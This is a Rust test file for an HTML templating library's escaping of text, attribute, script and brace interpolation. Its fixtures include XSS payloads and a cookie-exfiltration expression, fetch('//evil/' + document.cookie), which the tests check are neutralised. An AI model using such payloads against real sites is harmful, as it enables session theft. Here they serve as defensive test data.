//! The value type, and the escaping that makes it safe to build one.

use super::*;
use axum::response::IntoResponse;

/// What `@{value}` writes in element position.
fn text(value: &impl Render) -> String {
    let mut out = String::new();
    value.render_into(&mut out);
    out
}

/// What `@{value}` writes inside a quoted attribute.
fn attr(value: &impl Render) -> String {
    let mut out = String::new();
    value.render_attr_into(&mut out);
    out
}

// ------------------------------------------------------------------ escaping

#[test]
fn text_escapes_what_would_open_a_tag() {
    assert_eq!(text(&"<script>"), "&lt;script&gt;");
    assert_eq!(text(&"a & b"), "a &amp; b");
}

/// Unlike compile-time markup, a value the author did not write is escaped
/// unconditionally — an entity in it came from data, not from the page.
#[test]
fn a_value_has_no_entities_to_preserve() {
    assert_eq!(text(&"&amp;"), "&amp;amp;");
}

#[test]
fn an_attribute_also_escapes_the_quotes() {
    assert_eq!(attr(&"a\"b"), "a&quot;b");
    assert_eq!(attr(&"a'b"), "a&#39;b");
    assert_eq!(attr(&"<&>"), "&lt;&amp;&gt;");
}

/// A quote in element content cannot break out of anything, so it stays as
/// it is — and a page full of prose keeps its punctuation.
#[test]
fn text_leaves_quotes_alone() {
    assert_eq!(text(&"it's \"fine\""), "it's \"fine\"");
}

#[test]
fn escaping_leaves_everything_else_untouched() {
    assert_eq!(text(&"héllo — 世界 🌍"), "héllo — 世界 🌍");
    assert_eq!(text(&""), "");
}

/// The classic injection, in both positions.
#[test]
fn an_injected_payload_cannot_escape() {
    let payload = "\"><script>alert(1)</script>";
    assert!(!attr(&payload).contains('<'));
    assert!(!attr(&payload).contains('"'));
    assert!(!text(&payload).contains('<'));
}

// -------------------------------------------------------------- the value

/// The one door raw markup comes in through.
#[test]
fn from_raw_trusts_its_caller() {
    let html = Html::from_raw("<b>bold</b>".to_string());
    assert_eq!(html.as_str(), "<b>bold</b>");
}

#[test]
fn escape_wraps_a_string_safely() {
    assert_eq!(Html::escape("<b>").as_str(), "&lt;b&gt;");
}

#[test]
fn a_value_can_be_taken_apart() {
    let html = Html::from_raw("<p>x</p>".to_string());
    assert!(!html.is_empty());
    assert!(Html::default().is_empty());
    assert_eq!(html.into_string(), "<p>x</p>");
}

/// A `children` argument is mandatory, so a caller with nothing to put
/// inside needs a value that renders to nothing.
#[test]
fn empty_is_the_children_a_caller_has_none_of() {
    let children = Html::empty();
    assert!(children.is_empty());
    assert_eq!(text(&children), "");
}

// ----------------------------------------------------------- script source
// `@{…}` inside a `<script>` writes JS source, so its tests check that source
// rather than escaped HTML. See `RenderJs` and `Json` in `html.rs`.

fn js(value: &impl RenderJs) -> String {
    let mut out = String::new();
    value.render_js_into(&mut out);
    out
}

/// A number lands as its literal, the way the author would have written it.
#[test]
fn a_number_interpolates_as_a_js_number() {
    assert_eq!(js(&42u32), "42");
    assert_eq!(js(&-7i64), "-7");
    assert_eq!(js(&1.5f64), "1.5");
    assert_eq!(js(&usize::MAX), usize::MAX.to_string());
}

/// A flag is its JS literal — the same as the HTML one, by coincidence of the
/// two languages sharing the spelling.
#[test]
fn a_bool_interpolates_as_true_or_false() {
    assert_eq!(js(&true), "true");
    assert_eq!(js(&false), "false");
}

/// A string lands as a quoted JS literal — the spelling `pp.state(…)`, and
/// JS itself, expect — not as bare text the way HTML does.
#[test]
fn a_string_interpolates_as_a_quoted_js_literal() {
    assert_eq!(js(&"Ada"), "\"Ada\"");
    assert_eq!(js(&String::from("Ada")), "\"Ada\"");
}

/// A smart apostrophe and a quote are JSON-string-escaped — both so the
/// literal stays valid JS, and so a string a user typed cannot break out of
/// the script body's quoting.
#[test]
fn a_string_is_quoted_and_escaped() {
    assert_eq!(js(&"it's \"fine\""), "\"it's \\\"fine\\\"\"");
}

/// `None` is JS `null`; `Some(v)` is the value — the literal an optional
/// becomes in source, rather than the nothing `Render` writes for one.
#[test]
fn an_option_interpolates_as_null_or_its_value() {
    assert_eq!(js(&Some(42u32)), "42");
    assert_eq!(js(&None::<u32>), "null");
}

/// A reference is its target, so `@{&value}` is the borrowed-prop form.
#[test]
fn a_reference_renders_js_as_its_target() {
    let owned = String::from("Ada");
    assert_eq!(js(&&owned), "\"Ada\"");
}

/// A struct goes through `serde_json` and lands as a JSON object — the
/// spelling `pp.state(…)` is meant to be seeded with, not a hand-built one.
#[test]
fn a_struct_interpolates_as_json() {
    #[derive(serde::Serialize)]
    struct User {
        name: &'static str,
        admin: bool,
    }
    let user = User {
        name: "Ada",
        admin: true,
    };
    assert_eq!(js(&Json(&user)), "{\"name\":\"Ada\",\"admin\":true}");
}

/// `</script>` carries its payload through the body, rewritten so the HTML
/// parser does not see the closing tag the string is named after.
#[test]
fn a_string_with_a_script_close_is_neutralised() {
    let payload = "</script><script>alert(1)</script>";
    assert!(!js(&payload).contains("</script>"));
    assert!(!js(&payload).contains("<script"));
    // The JS parser decodes the escape back to `<`; the HTML parser does not
    // see a tag start. `>` is harmless inside a script body — the HTML parser
    // only ends `<script>` on the `</` sequence — so it stays as a literal.
    assert_eq!(
        js(&payload),
        "\"\\u003c/script>\\u003cscript>alert(1)\\u003c/script>\""
    );
}

/// A nested struct that carries the payload inside a string field is also
/// neutralised — `serde_json` puts it inside a quoted value and the rewrite
/// removes the `<` before the HTML parser sees it.
#[test]
fn a_json_string_field_is_neutralised_too() {
    #[derive(serde::Serialize)]
    struct Carrier {
        note: String,
    }
    let carrier = Carrier {
        note: "</script>".into(),
    };
    let rendered = js(&Json(&carrier));
    assert!(!rendered.contains("</script>"));
}

/// The fast path: a value whose JSON has no `<` ships the bytes as-is, so a
/// number or an unencrypted struct does not pay for the rewrite.
#[test]
fn a_script_value_without_a_lt_passes_through() {
    assert_eq!(js(&Json(&42u32)), "42");
}

/// A list is several blocks, because each `html!` renders one parent
/// element. This is how they become the one value a `children` takes.
#[test]
fn concat_joins_fragments_in_order() {
    let parts = vec![
        Html::from_raw("<li>a</li>".to_string()),
        Html::from_raw("<li>b</li>".to_string()),
    ];
    assert_eq!(Html::concat(parts).as_str(), "<li>a</li><li>b</li>");
}

#[test]
fn concat_of_nothing_is_empty() {
    assert!(Html::concat(Vec::new()).is_empty());
}

/// Joining does not re-escape: the pieces came out of `html!` already, and
/// running them through the text rules again would show their own tags.
#[test]
fn concat_leaves_its_pieces_alone() {
    let parts = vec![
        Html::escape("a & b"),
        Html::from_raw("<b>c</b>".to_string()),
    ];
    assert_eq!(Html::concat(parts).as_str(), "a &amp; b<b>c</b>");
}

/// This is what makes `@{children}` and nested components compose: an `Html`
/// has been escaped already, so escaping it again would show its own tags.
#[test]
fn html_passes_through_unescaped() {
    let inner = Html::from_raw("<b>bold</b>".to_string());
    assert_eq!(text(&inner), "<b>bold</b>");
}

// -------------------------------------------------------------- the values

#[test]
fn strings_render_either_way_round() {
    assert_eq!(text(&String::from("<b>")), "&lt;b&gt;");
    assert_eq!(text(&"<b>"), "&lt;b&gt;");
    assert_eq!(attr(&String::from("\"")), "&quot;");
}

/// `@{&value}` is what interpolating a borrowed prop looks like.
#[test]
fn a_reference_renders_as_its_target() {
    let owned = String::from("<b>");
    assert_eq!(text(&&owned), "&lt;b&gt;");
    assert_eq!(attr(&&owned), "&lt;b&gt;");
}

/// The usual way to make an attribute or a block conditional.
#[test]
fn an_option_renders_nothing_when_empty() {
    assert_eq!(text(&Some("x")), "x");
    assert_eq!(text(&None::<&str>), "");
    assert_eq!(attr(&Some("\"")), "&quot;");
    assert_eq!(attr(&None::<&str>), "");
}

#[test]
fn numbers_and_flags_need_no_escaping() {
    assert_eq!(text(&42u32), "42");
    assert_eq!(text(&-7i64), "-7");
    assert_eq!(text(&1.5f64), "1.5");
    assert_eq!(text(&true), "true");
    assert_eq!(text(&'x'), "x");
    assert_eq!(text(&usize::MAX), usize::MAX.to_string());
}

// ------------------------------------------------------------- responding

#[test]
fn a_page_is_served_as_html() {
    let res = Html::from_raw("<p>x</p>".to_string()).into_response();
    assert_eq!(
        res.headers().get(axum::http::header::CONTENT_TYPE).unwrap(),
        "text/html; charset=utf-8"
    );
}

/// Layout layers sit above every route in their subtree. Without this marker
/// a `route.rs` returning JSON would come back wrapped in a page shell.
#[test]
fn a_page_is_marked_for_the_layout_layers() {
    let res = Html::from_raw("<p>x</p>".to_string()).into_response();
    assert!(res.extensions().get::<PageBody>().is_some());
}

// ------------------------------------------------------- PulsePoint braces

/// PulsePoint compiles the rendered page, and braces are not HTML-special: a
/// value's `{…}` would arrive as an expression the browser evaluates. Each
/// brace is written as a character reference instead, in text and in
/// attributes.
#[test]
fn a_value_cannot_open_a_pulsepoint_expression() {
    let stored = "{fetch('//evil/' + document.cookie)}";
    assert_eq!(
        text(&stored),
        "&#123;fetch('//evil/' + document.cookie)&#125;"
    );
    assert_eq!(
        attr(&stored),
        "&#123;fetch(&#39;//evil/&#39; + document.cookie)&#125;"
    );
    assert_eq!(Html::escape("{x}").as_str(), "&#123;x&#125;");
}

/// A `char` is a value like any other: one character of stored text can be
/// the `<`, the quote or the brace.
#[test]
fn a_character_is_escaped_like_a_string() {
    for special in ['<', '>', '&', '"', '\'', '{', '}'] {
        assert_eq!(text(&special), text(&special.to_string()), "{special}");
        assert_eq!(attr(&special), attr(&special.to_string()), "{special}");
    }
    assert_eq!(text(&'<'), "&lt;");
    assert_eq!(attr(&'"'), "&quot;");
    assert_eq!(text(&'{'), "&#123;");
    assert_eq!(text(&'a'), "a");
}

/// `Html::from_raw` is the trust boundary: markup built through it keeps its
/// braces live, the way an authored `{…}` binding does.
#[test]
fn trusted_markup_keeps_its_bindings() {
    assert_eq!(
        text(&Html::from_raw("<b>{count}</b>".into())),
        "<b>{count}</b>"
    );
}

fn deferred(markup: &str) -> String {
    let mut out = String::new();
    render_deferred_children(&Html::from_raw(markup.into()), &mut out);
    out
}

fn guarded(markup: &str) -> String {
    let mut out = String::from(markup);
    guard_binding_dollar(&mut out);
    out
}

#[test]
fn a_dollar_before_a_binding_becomes_a_binding_of_its_own() {
    assert_eq!(guarded("<p>$"), "<p>{\"$\"}");
    assert_eq!(guarded("US$"), "US{\"$\"}");
    assert_eq!(guarded("$"), "{\"$\"}");
}

/// A run moves whole: a sign left behind would touch the brace written for
/// the one after it.
#[test]
fn every_trailing_dollar_moves() {
    assert_eq!(guarded("$$"), "{\"$\"}{\"$\"}");
    assert_eq!(guarded("a$&#36;$"), "a{\"$\"}{\"$\"}{\"$\"}");
}

/// The browser's parse turns each of these into the sign itself.
#[test]
fn a_dollar_reference_is_a_dollar() {
    for reference in [
        "&#36;", "&#036;", "&#x24;", "&#X24;", "&#x0024;", "&dollar;",
    ] {
        assert_eq!(guarded(reference), "{\"$\"}", "{reference}");
    }
}

#[test]
fn nothing_else_beside_a_binding_changes() {
    for markup in [
        "",
        "<p>",
        "$ ",
        "$<b>",
        "&amp;",
        "&#37;",
        "&#x25;",
        "&#;",
        "&#+36;",
        "&Dollar;",
        // Doubled, the reference is the text the author asked to show.
        "&amp;#36;",
        "a;",
    ] {
        assert_eq!(guarded(markup), markup);
    }
}

/// Inside the root layout's deferred template a single-layer reference is
/// raised one layer, so the browser's parse leaves `&#123;` for the runtime
/// to render as a brace.
#[test]
fn deferred_children_raise_every_single_layer_brace_reference() {
    assert_eq!(
        deferred("<p>&#123;x&#125;</p>"),
        "<p>&amp;#123;x&amp;#125;</p>"
    );
    assert_eq!(
        deferred("<i title=\"&#X7B;&lbrace;&RBRACE;&#x7d;\"></i>"),
        "<i title=\"&amp;#X7B;&amp;lbrace;&amp;RBRACE;&amp;#x7d;\"></i>"
    );
}

/// What `html!` already doubled, other references, and live bindings pass
/// through unchanged.
#[test]
fn deferred_children_leave_everything_else_alone() {
    let markup = "<p>&amp;#123;a&amp;#125; &amp; &lt;b&gt; &#160; {count} &#1234;</p>";
    assert_eq!(deferred(markup), markup);
}

/// Script and style bodies are raw text the browser never decodes, so a
/// reference there is source and stays as written.
#[test]
fn deferred_children_skip_raw_text_elements() {
    let markup = "<script>const s = \"&#123;\";</script><STYLE>a::after{content:\"&#125;\"}</STYLE><p>&#123;</p>";
    assert_eq!(
        deferred(markup),
        "<script>const s = \"&#123;\";</script><STYLE>a::after{content:\"&#125;\"}</STYLE><p>&amp;#123;</p>"
    );
    assert_eq!(
        deferred("<scripted>&#123;</scripted>"),
        "<scripted>&amp;#123;</scripted>"
    );
    assert_eq!(deferred("<script>&#123;"), "<script>&#123;");
}

/// Tags are read only as far as a reference makes it necessary, and in
/// order: a reference between two scripts is outside both, and one in the
/// second script is inside it.
#[test]
fn deferred_children_tell_a_reference_between_scripts_from_one_inside() {
    let markup = "<script>a</script><b>&#123;</b><span>x</span><script>\"&#125;\"</script>&rbrace;";
    assert_eq!(
        deferred(markup),
        "<script>a</script><b>&amp;#123;</b><span>x</span><script>\"&#125;\"</script>&amp;rbrace;"
    );
    // A `<script` inside a script's own text opens nothing.
    assert_eq!(
        deferred("<script>'<script>'</script>&#123;<style>&#123;</style>"),
        "<script>'<script>'</script>&amp;#123;<style>&#123;</style>"
    );
}

fn document_children(markup: &str) -> String {
    let mut out = String::new();
    render_document_children(&Html::from_raw(markup.into()), "layout_x", &mut out);
    out
}

/// Children with no client code are served live, inside the layout-invisible
/// element the runtime would have made of the template, so the page shows
/// without JavaScript. The element is marked `pp-static`, so the runtime keeps
/// it as served. A `<style>` body's braces are CSS.
#[test]
fn static_document_children_are_served_live() {
    for markup in [
        "<main pp-component=\"page_x\"><h1>Docs</h1><p>a &amp; b &lt;c&gt;</p></main>",
        "<main><style>p{color:red}</style><p>styled</p></main>",
        "<ul><!--pp:list_x--><li>a</li><!--/pp--></ul>",
        "",
    ] {
        assert_eq!(document_children(markup), live(markup), "{markup}");
    }
}

fn live(markup: &str) -> String {
    format!(
        "<pp-fragment style=\"display:contents\" pp-component=\"layout_x\" pp-static>{markup}</pp-fragment>"
    )
}

/// A brace reference is text, not client code: a value's brace, or one an
/// author wrote. Served live, each is one layer for the browser to decode —
/// an authored one, which `html!` sends doubled, comes down a layer — and the
/// page shows a brace. Inside `<style>` and `<script>` nothing is decoded, so
/// nothing changes.
#[test]
fn brace_references_are_served_live_as_text() {
    for (markup, served) in [
        ("<p>&#123;data&#125;</p>", "<p>&#123;data&#125;</p>"),
        (
            "<p title=\"&#123;x&#125;\">&amp;#123;authored&amp;#125;</p>",
            "<p title=\"&#123;x&#125;\">&#123;authored&#125;</p>",
        ),
        ("<p>&LBrace;</p>", "<p>&LBrace;</p>"),
        ("<p>&amp;#x7B; &AMP;lbrace;</p>", "<p>&#x7B; &lbrace;</p>"),
        (
            "<p>a &amp; b &amp;amp; c</p>",
            "<p>a &amp; b &amp;amp; c</p>",
        ),
        (
            "<style>p::after{content:\"&amp;#123;\"}</style><p>&amp;#125;</p>",
            "<style>p::after{content:\"&amp;#123;\"}</style><p>&#125;</p>",
        ),
    ] {
        assert_eq!(document_children(markup), live(served), "{markup}");
    }
}

/// Anything the runtime evaluates or mounts keeps the deferred template, and
/// is raised one layer inside it as before: a binding, a script, a loop or
/// owned children.
#[test]
fn document_children_with_client_code_stay_deferred() {
    for markup in [
        "<p>{count}</p>",
        "<button onclick=\"{save()}\">s</button>",
        "<main><script pp-script=\"s1\"></script></main>",
        "<ul><template pp-for=\"r in rows\"><li>x</li></template></ul>",
        "<div><TEMPLATE pp-owner=\"page_x\">x</TEMPLATE></div>",
        "<p>{count} &#123;data&#125;</p>",
    ] {
        let mut deferred_form = String::from("<template pp-component=\"layout_x\">");
        deferred_form.push_str(&deferred(markup));
        deferred_form.push_str("</template>");
        assert_eq!(document_children(markup), deferred_form, "{markup}");
    }
    // A closing brace on its own opens nothing.
    assert!(document_children("<p>a } b</p>").starts_with("<pp-fragment"));
}

/// Integers write their own digits, the sign and both ends of the range
/// included.
#[test]
fn integers_render_their_digits() {
    assert_eq!(text(&0_u8), "0");
    assert_eq!(text(&7_usize), "7");
    assert_eq!(text(&100_u32), "100");
    assert_eq!(text(&-1_i8), "-1");
    assert_eq!(text(&i8::MIN), "-128");
    assert_eq!(text(&i64::MIN), i64::MIN.to_string());
    assert_eq!(text(&u64::MAX), u64::MAX.to_string());
    assert_eq!(text(&isize::MAX), isize::MAX.to_string());
    assert_eq!(text(&u128::MAX), u128::MAX.to_string());
    assert_eq!(text(&i128::MIN), i128::MIN.to_string());
    assert_eq!(attr(&-42_i32), "-42");
}

/// Text is copied in runs between the characters it escapes, and a run may
/// hold characters of any width.
#[test]
fn escaping_copies_the_runs_between_what_it_escapes() {
    assert_eq!(text(&"é<ñ>&日本{}"), "é&lt;ñ&gt;&amp;日本&#123;&#125;");
    assert_eq!(text(&"<"), "&lt;");
    assert_eq!(text(&"a<"), "a&lt;");
    assert_eq!(text(&"<a"), "&lt;a");
    assert_eq!(attr(&"\"é'"), "&quot;é&#39;");
    assert_eq!(text(&""), "");
}

/// The first piece's buffer is the one a list grows into.
#[test]
fn concat_of_many_rows_holds_every_row() {
    let rows = (0..50).map(|n| Html::from_raw(format!("<li>{n}</li>")));
    let joined = Html::concat(rows);
    assert!(joined.as_str().starts_with("<li>0</li><li>1</li>"));
    assert!(joined.as_str().ends_with("<li>49</li>"));
    assert_eq!(joined.as_str().matches("<li>").count(), 50);
}
